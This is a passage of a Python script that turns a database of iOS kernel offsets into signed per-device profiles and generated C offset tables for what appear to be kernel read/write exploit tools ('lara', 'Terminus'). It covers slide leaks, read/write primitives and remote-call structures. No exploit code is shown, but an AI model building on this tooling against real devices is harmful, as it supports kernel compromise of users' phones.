                errs.append(f"{ident}: terminus_port.remote_call missing {k}")
        if kl.get("remote_call_tro_lock_return") != tro or kl.get("remote_call_tro_spill_from_fp") != -0x48:
            errs.append(f"{ident}: kernel_layout remoteCall fields mismatch")
        if kl.get("remote_call_thread_mutex_offset") != mutex_new or kl.get("remote_call_thread_ipc_active_offset") != (ast - 1 if isinstance(ast, int) else None):
            errs.append(f"{ident}: kernel_layout remoteCall mutex/ipc mismatch")
        if kl.get("remote_call_exception_action_size") != 0x20:
            errs.append(f"{ident}: kernel_layout exception_action_size mismatch")

    sk = tp.get("socket")
    if not isinstance(sk, dict):
        errs.append(f"{ident}: terminus_port.socket missing")
    else:
        if hwx == 1:
            if not (sk.get("socket_aperture_count_pointer") == 0 and sk.get("socket_aperture_table_pointer") == 0 and
                    sk.get("ptov_enabled") == 0 and sk.get("ptov_count_pointer") == 0 and sk.get("ptov_table_pointer") == 0):
                errs.append(f"{ident}: A12X socket/PTOV keys must be 0 in new block")
            if "socket_aperture_count_pointer" in ex or "ptov_enabled" in ex:
                errs.append(f"{ident}: A12X old extra_db_offsets changed")
            if "socket_aperture_count_pointer" in (lman.get("carrier_offsets") or {}):
                errs.append(f"{ident}: A12X old carrier_offsets changed")
        else:
            if not all(sk.get(k) for k in ("socket_pid_hash_descriptor", "socket_aperture_count_pointer",
                                           "socket_aperture_table_pointer", "socket_debug",
                                           "ptov_enabled", "ptov_count_pointer", "ptov_table_pointer")):
                errs.append(f"{ident}: socket/PTOV fields incomplete")
        if sk.get("socket_globals_complete") != (hwx != 1):
            errs.append(f"{ident}: socket_globals_complete mismatch")

    sl = tp.get("slide_leak")
    old_sl = lman.get("slide_leak")
    if not isinstance(sl, dict) or not isinstance(old_sl, dict):
        errs.append(f"{ident}: terminus_port.slide_leak missing")
    else:
        lz = bool((old_sl.get("triggers") or {}).get("lzfse_bvxn", {}).get("available"))
        if sl.get("lzfse_bvxn_available") != lz or sl.get("lzfse_bvxn_flag") != lz:
            errs.append(f"{ident}: terminus_port.slide_leak LZFSE flag mismatch")
        if sl.get("preferred") != old_sl.get("preferred"):
            errs.append(f"{ident}: terminus_port.slide_leak preferred mismatch")
        if lz:
            if sl.get("fallback") != "none" or sl.get("requires_cached_or_seeded_slide"):
                errs.append(f"{ident}: terminus_port.slide_leak fallback should be none")
        else:
            if sl.get("fallback") != "slide_pin" or not sl.get("requires_cached_or_seeded_slide") or not sl.get("fallback_available"):
                errs.append(f"{ident}: terminus_port.slide_leak 27.3 fallback invalid")
        cands = (lman.get("slide_pin") or {}).get("candidates") or []
        if sl.get("slide_pin_candidates") != cands or sl.get("slide_pin_candidate_count") != len(cands):
            errs.append(f"{ident}: terminus_port.slide_leak candidates mismatch")
    return errs


def build_lara(b: dict) -> tuple[dict, str, str | None]:
    offs = b["offsets"]
    dev = b["build"]["device"]
    bld = b["build"]["build"]
    ident = sanitize_id(dev, bld)
    lara_offsets = {}
    missing = []
    for var, dbname in LARA_VAR_TO_DB.items():
        if dbname in offs and isinstance(offs[dbname], int):
            lara_offsets[var] = offs[dbname]
        else:
            missing.append(var)
    extra = {k: v for k, v in sorted(offs.items()) if k not in set(LARA_VAR_TO_DB.values()) and isinstance(v, (int, str))}
    table_sub = device_hwx.ane_hwx_cpu_subtype(dev)
    offs_sub = offs.get("hwx_cpusubtype") if isinstance(offs.get("hwx_cpusubtype"), int) else None
    if table_sub is not None and offs_sub is not None and table_sub != offs_sub:
        raise ValueError(f"{dev} {bld}: extracted hwx_cpusubtype {offs_sub} != device table {table_sub}")
    hwx_subtype = table_sub if table_sub is not None else offs_sub
    hwx_source = "device-table+of2" if table_sub is not None and offs_sub is not None else (
        "device-table" if table_sub is not None else ("of2" if offs_sub is not None else None))
    if hwx_subtype is not None:
        extra["ane_hwx_cpu_subtype"] = hwx_subtype
    # Explicit aliases for RemoteCall consumers (thread_options/task_exc_guard
    # are lara-mapped; mirror them and thread_machine_flags in extra_db_offsets).
    for alias, src in (("thread_machine_flags", "thread_jop_flags"),
                       ("thread_options", "thread_options"),
                       ("task_exc_guard", "task_exc_guard"),
                       ("task_itk_space", "task_itk_space")):
        if isinstance(offs.get(src), int):
            extra[alias] = offs[src]
    manifest = {
        "schema": 1,
        "machine": dev,
        "build": bld,
        "kernel_sha256": b["build"]["kernel_sha256"],
        "generated_from": "data/offsets.db",
        "generated_at": now_iso(),
        "lara_offsets": lara_offsets,
        "lara_offsets_hex": {k: f"0x{v:x}" for k, v in lara_offsets.items()},
        "missing": missing,
        "completeness": {"covered": len(lara_offsets), "total": len(LARA_VAR_TO_DB)},
        "extra_db_offsets": extra,
        "carrier_offsets": {k: offs[k] for k in CARRIER_DB_NAMES if k in offs},
    }
    if hwx_subtype is not None:
        manifest["ane_hwx_cpu_subtype"] = hwx_subtype
        manifest["ane_hwx_cpu_subtype_source"] = hwx_source
    if isinstance(offs.get("static_kernel_base"), int):
        manifest["va_layout"] = va_layout_for_base(offs["static_kernel_base"])
    manifest["slide_leak"] = slide_leak_for_version(b["build"].get("version") or "")
    if b.get("slide_pin"):
        manifest["slide_pin"] = b["slide_pin"]
    if b.get("ane_template"):
        manifest["ane_template"] = b["ane_template"]
    manifest["templates"] = templates_for_offs(offs)
    ane_gen = ane_generation_from_kexts(b.get("kexts") or [])
    manifest["carrier"] = {
        "schema": 1,
        "static_kernel_base": offs.get("static_kernel_base"),
        "image_size": offs.get("image_size"),
        "text_exec_base": offs.get("text_exec_base"),
        "text_exec_probe_size": offs.get("text_exec_probe_size"),
        "trace_ring_base": offs.get("trace_ring_base"),
        "trace_ring_counter": offs.get("trace_ring_counter"),
        "scratch_base": offs.get("scratch_base"),
        "scratch_size": offs.get("scratch_size"),
        "read_post_object_link_offset": offs.get("read_post_object_link_offset"),
        "read_sink_low_plane": offs.get("read_sink_low_plane"),
        "read_sink_high_plane": offs.get("read_sink_high_plane"),
        "write_low_plane": offs.get("write_low_plane"),
        "write_high_plane": offs.get("write_high_plane"),
        "exact_bind_vector_offset": offs.get("exact_bind_vector_offset"),
        "zero_map_count": offs.get("zero_map_count"),
        "hwx_cpusubtype": offs.get("hwx_cpusubtype"),
        "ane_hwx_cpu_subtype": hwx_subtype,
        "ane_generation": ane_gen,
        "capabilities": offs.get("capabilities"),
        "capabilities_names": offs.get("capabilities_names"),
        "socket_pid_hash_descriptor": offs.get("socket_pid_hash_descriptor", 0),
        "socket_aperture_count_pointer": offs.get("socket_aperture_count_pointer", 0),
        "socket_aperture_table_pointer": offs.get("socket_aperture_table_pointer", 0),
        "socket_debug": offs.get("socket_debug", 0),
        "ptov_enabled": offs.get("ptov_enabled", 0),
        "ptov_count_pointer": offs.get("ptov_count_pointer", 0),
        "ptov_table_pointer": offs.get("ptov_table_pointer", 0),
        "pmap_root_tte": offs.get("pmap_root_tte"),
        "pmap_root_ttep": offs.get("pmap_root_ttep"),
    }
    manifest["read_relay"] = {
        "schema": 1,
        "host_vm_info64_control_base": offs.get("host_vm_info64_control_base"),
        "host_vm_info64_data_base": offs.get("host_vm_info64_data_base"),
        "host_vm_info64_size": offs.get("host_vm_info64_size"),
        "host_stats_umull_site": offs.get("host_stats_umull_site"),
        "host_stats_variant": offs.get("host_stats_variant"),
        "read_post_object_link_offset": offs.get("read_post_object_link_offset"),
        "read_sink_low_plane": offs.get("read_sink_low_plane"),
        "read_sink_high_plane": offs.get("read_sink_high_plane"),
        "write_low_plane": offs.get("write_low_plane"),
        "write_high_plane": offs.get("write_high_plane"),
        "read_template": offs.get("read_template"),
        "read_template_size": offs.get("read_template_size"),
        "read_template_sha256": offs.get("read_template_sha256"),
        "write_template": offs.get("write_template"),
        "write_template_size": offs.get("write_template_size"),
        "write_template_sha256": offs.get("write_template_sha256"),
        "exact_write_template": offs.get("exact_write_template"),
        "exact_write_template_size": offs.get("exact_write_template_size"),
        "exact_write_template_sha256": offs.get("exact_write_template_sha256"),
        "zero_template": offs.get("zero_template"),
        "zero_template_size": offs.get("zero_template_size"),
        "zero_template_sha256": offs.get("zero_template_sha256"),
        "zero_map_count": offs.get("zero_map_count"),
        "exact_bind_vector_offset": offs.get("exact_bind_vector_offset"),
        "scratch_base": offs.get("scratch_base"),
        "scratch_size": offs.get("scratch_size"),
    }
    manifest["bulk_read"] = {
        "schema": 1,
        "control_base": offs.get("bulk_read_control_base"),
        "data_base": offs.get("bulk_read_data_base"),
        "flavor": offs.get("bulk_read_flavor"),
        "count": offs.get("bulk_read_count"),
        "ack_control_base": offs.get("bulk_read_ack_control_base"),
        "ack_data_base": offs.get("bulk_read_ack_data_base"),
        "ack_flavor": offs.get("bulk_read_ack_flavor"),
        "ack_count": offs.get("bulk_read_ack_count"),
        "host_vm_info64_control_base": offs.get("host_vm_info64_control_base"),
        "host_vm_info64_data_base": offs.get("host_vm_info64_data_base"),
        "host_vm_info64_size": offs.get("host_vm_info64_size"),
    }
    manifest["remote_call"] = remote_call_for(extra, lara_offsets)
    manifest["terminus_port"] = build_terminus_port(b, manifest)
    inv_errs = structural_invariant_errors(dev, bld, manifest, b.get("kexts") or [])
    inv_errs.extend(terminus_port_errors(dev, bld, manifest, b.get("kexts") or []))
    if inv_errs:
        raise ValueError("; ".join(inv_errs))
    fn = f"apply_offsets_{c_ident(dev, bld)}"
    lines = [f"// Generated from data/offsets.db for {dev} {bld} (kernel {b['build']['kernel_sha256'][:16]}...)"]
    if missing:
        lines.append(f"// INCOMPLETE: {len(missing)} lara offset(s) missing: {', '.join(missing)}")
    lines.append(f"static void {fn}(void) {{")
    for var in sorted(LARA_VAR_TO_DB):
        if var in lara_offsets:
            lines.append(f"    {var} = 0x{lara_offsets[var]:x};")
    for var in missing:
        lines.append(f"    // MISSING: {var} = <not extracted for this build>;")
    lines.append("}")
    block = "\n".join(lines) + "\n"
    return manifest, block, (None if missing else fn)


def main(argv=None):
    ap = argparse.ArgumentParser()
    ap.add_argument("--db", default="data/offsets.db")
    ap.add_argument("--out-dir", default="profiles")
    ap.add_argument("--device", default="")
    ap.add_argument("--build", default="")
    ap.add_argument("--signing-key", default=os.environ.get("OFFSETS_SIGNING_KEY", ""),
                    help="Ed25519 private key PEM (or env OFFSETS_SIGNING_KEY); required for signed profiles")
    ap.add_argument("--public-key", default=signing.PUBLIC_KEY_DEFAULT)
    args = ap.parse_args(argv)
    if not args.signing_key:
        raise SystemExit("FAIL-CLOSED: --signing-key (or OFFSETS_SIGNING_KEY) is required to sign profiles")
    if not Path(args.signing_key).is_file():
        raise SystemExit(f"FAIL-CLOSED: signing key not found: {args.signing_key}")

    out_dir = Path(args.out_dir)
    term_dir = out_dir / "terminus"
    term_json_dir = term_dir / "device_profiles"
    term_entry_dir = term_dir / "entries"
    lara_dir = out_dir / "lara"
    for d in (term_json_dir, term_entry_dir, lara_dir):
        d.mkdir(parents=True, exist_ok=True)

    builds = load_db(Path(args.db))
    if args.device:
        builds = [b for b in builds if b["build"]["device"] == args.device]
    if args.build:
        builds = [b for b in builds if b["build"]["build"] == args.build]
    if not builds:
        raise SystemExit("no builds selected from database")

    all_entries = []
    all_lara_blocks = []
    dispatch = []
    index = []
    lara_raw = {}
    for b in builds:
        dev, bld = b["build"]["device"], b["build"]["build"]
        ident = sanitize_id(dev, bld)
        tpath = term_json_dir / f"{ident}.json"
        old_tgen = None
        if tpath.is_file():
            try:
                old_tgen = json.loads(tpath.read_text()).get("generated_at")
            except Exception:
                old_tgen = None
        tprof, entry, _ = build_terminus(b)
        if old_tgen:
            tprof["generated_at"] = old_tgen
        tpath.write_text(json.dumps(tprof, indent=2, sort_keys=True) + "\n")
        (term_entry_dir / f"{ident}.c").write_text(
            f"// Terminus target profile for {dev} {bld} generated from data/offsets.db\n" + entry
        )
        all_entries.append(entry)
        lpath = lara_dir / f"{ident}.json"
        old_lgen = None
        if lpath.is_file():
            try:
                old_lgen = json.loads(lpath.read_text()).get("profile", {}).get("generated_at")
            except Exception:
                old_lgen = None
        lman, lblock, fn = build_lara(b)
        if old_lgen:
            lman["generated_at"] = old_lgen
        lman["kernel_uuid"] = b["build"].get("kernel_uuid") or ""
        envelope = signing.sign_profile(lman, dev, bld, lman["kernel_uuid"], args.signing_key)
        lpath.write_text(json.dumps(envelope, indent=2, sort_keys=True) + "\n")
        lara_raw[ident] = (lman, envelope)
        (lara_dir / f"offsets_{ident.replace(',', '_')}.m").write_text(lblock)
        all_lara_blocks.append(lblock)
        if fn:
            dispatch.append((dev, bld, fn))
        entry = {
            "device": dev, "build": bld, "version": b["build"].get("version"),
            "kernel_uuid": b["build"].get("kernel_uuid") or "",
            "kernel_sha256": b["build"].get("kernel_sha256"),
            "sha256": envelope["sha256"],
            "signature_ed25519": envelope["signature_ed25519"],
            "profile": f"lara/{ident}.json",
            "terminus_profile": f"terminus/device_profiles/{ident}.json",
            "terminus_entry": f"terminus/entries/{ident}.c",
            "lara_profile": f"lara/{ident}.json",
            "lara_c": f"lara/offsets_{ident.replace(',', '_')}.m",
            "lara_completeness": lman["completeness"],
            "lara_missing": lman["missing"],
            "offset_count": len(b["offsets"]),
        }
        sp_summary = slide_pin_summary(lman.get("slide_pin"))
        if sp_summary:
            entry["slide_pin"] = sp_summary
        vl_summary = va_layout_summary(lman.get("va_layout"))
        if vl_summary:
            entry["va_layout"] = vl_summary
        sl_summary = slide_leak_summary(lman.get("slide_leak"))
        if sl_summary:
            entry["slide_leak"] = sl_summary
        if lman.get("ane_hwx_cpu_subtype") is not None:
            entry["ane_hwx_cpu_subtype"] = lman["ane_hwx_cpu_subtype"]
        at_summary = ane_template_summary(lman.get("ane_template"))
        if at_summary:
            entry["ane_template"] = at_summary
        tpl_summary = templates_summary(lman.get("templates"))
        if tpl_summary:
            entry["templates"] = tpl_summary
        index.append(entry)

    # Combined Terminus entries file (paste/merge into kProfiles[])
    combined = [
        "// AUTO-GENERATED by scripts/export_profiles.py from data/offsets.db.",
        "// Do not edit by hand. Merge these entries into sources/krw/target_profile.m kProfiles[].",
        "",
        "static const KRWTargetProfile kGeneratedProfiles[] = {",
        "".join(all_entries),
        "};",
        "",
    ]
    (term_dir / "target_profile_generated.m").write_text("\n".join(combined))

    # Combined lara generated file
    llines = [
        "// AUTO-GENERATED by scripts/export_profiles.py from data/offsets.db.",
        "// Do not edit by hand. Include after offsets.h; call lara_apply_generated_offsets().",
        "#include <string.h>",
        '#include "offsets.h"',
        "",
    ]
    llines.append("\n".join(all_lara_blocks))
    llines.append("int lara_apply_generated_offsets(const char *machine, const char *build) {")
    if dispatch:
        for dev, bld, fn in dispatch:
            llines.append(f'    if (!strcmp(machine, "{dev}") && !strcmp(build, "{bld}")) {{ {fn}(); return 0; }}')
    llines.append("    return -1; // fail closed: no complete generated profile for this exact machine+build")
    llines.append("}")
    llines.append("")
    (lara_dir / "offsets_generated.m").write_text("\n".join(llines))
    (lara_dir / "offsets_generated.h").write_text(
        "// AUTO-GENERATED by scripts/export_profiles.py from data/offsets.db.\n"
        "#ifndef LARA_OFFSETS_GENERATED_H\n#define LARA_OFFSETS_GENERATED_H\n"
        "#ifdef __cplusplus\nextern \"C\" {\n#endif\n"
        "int lara_apply_generated_offsets(const char *machine, const char *build);\n"
        "#ifdef __cplusplus\n}\n#endif\n#endif\n"
    )
    # Combined machine/build -> lara offsets JSON (for runtime/loadable consumers).
    all_json = {
        "schema": 1, "generated_at": now_iso(), "source_db": args.db,
        "builds": [
            {
                "machine": b["build"]["device"], "build": b["build"]["build"],
                "version": b["build"].get("version"),
                "kernel_uuid": b["build"].get("kernel_uuid") or "",
                "kernel_sha256": b["build"].get("kernel_sha256"),
                "sha256": lara_raw[sanitize_id(b["build"]["device"], b["build"]["build"])][1]["sha256"],
                "signature_ed25519": lara_raw[sanitize_id(b["build"]["device"], b["build"]["build"])][1]["signature_ed25519"],
                "profile": f"lara/{sanitize_id(b['build']['device'], b['build']['build'])}.json",
                "lara_offsets": lara_raw[sanitize_id(b["build"]["device"], b["build"]["build"])][0]["lara_offsets"],
                "carrier_offsets": lara_raw[sanitize_id(b["build"]["device"], b["build"]["build"])][0].get("carrier_offsets", {}),
                "ane_hwx_cpu_subtype": lara_raw[sanitize_id(b["build"]["device"], b["build"]["build"])][0].get("ane_hwx_cpu_subtype"),
                "va_layout": lara_raw[sanitize_id(b["build"]["device"], b["build"]["build"])][0].get("va_layout"),
                "slide_leak": lara_raw[sanitize_id(b["build"]["device"], b["build"]["build"])][0].get("slide_leak"),
                "slide_pin": lara_raw[sanitize_id(b["build"]["device"], b["build"]["build"])][0].get("slide_pin"),
                "ane_template": lara_raw[sanitize_id(b["build"]["device"], b["build"]["build"])][0].get("ane_template"),
                "templates": lara_raw[sanitize_id(b["build"]["device"], b["build"]["build"])][0].get("templates"),
                "carrier": lara_raw[sanitize_id(b["build"]["device"], b["build"]["build"])][0].get("carrier"),
                "read_relay": lara_raw[sanitize_id(b["build"]["device"], b["build"]["build"])][0].get("read_relay"),
                "bulk_read": lara_raw[sanitize_id(b["build"]["device"], b["build"]["build"])][0].get("bulk_read"),
                "remote_call": lara_raw[sanitize_id(b["build"]["device"], b["build"]["build"])][0].get("remote_call"),
                "completeness": lara_raw[sanitize_id(b["build"]["device"], b["build"]["build"])][0]["completeness"],
            }
            for b in builds
        ],
    }
    (lara_dir / "offsets_all.json").write_text(json.dumps(all_json, indent=2, sort_keys=True) + "\n")

    manifest = {
        "schema": 1,
        "generated_at": now_iso(),
        "source_db": args.db,
        "public_key": args.public_key,
        "builds": index,
        "lara_dispatch_entries": [{"machine": d, "build": b, "function": f} for d, b, f in dispatch],
    }
    signed_manifest = signing.sign_index(manifest, args.signing_key)
    (out_dir / "index.json").write_text(json.dumps(signed_manifest, indent=2, sort_keys=True) + "\n")
    print(json.dumps({"profiles": len(index), "lara_complete": len(dispatch), "signed": len(index),
                      "public_key": args.public_key, "out_dir": str(out_dir)}))


if __name__ == "__main__":
    main()
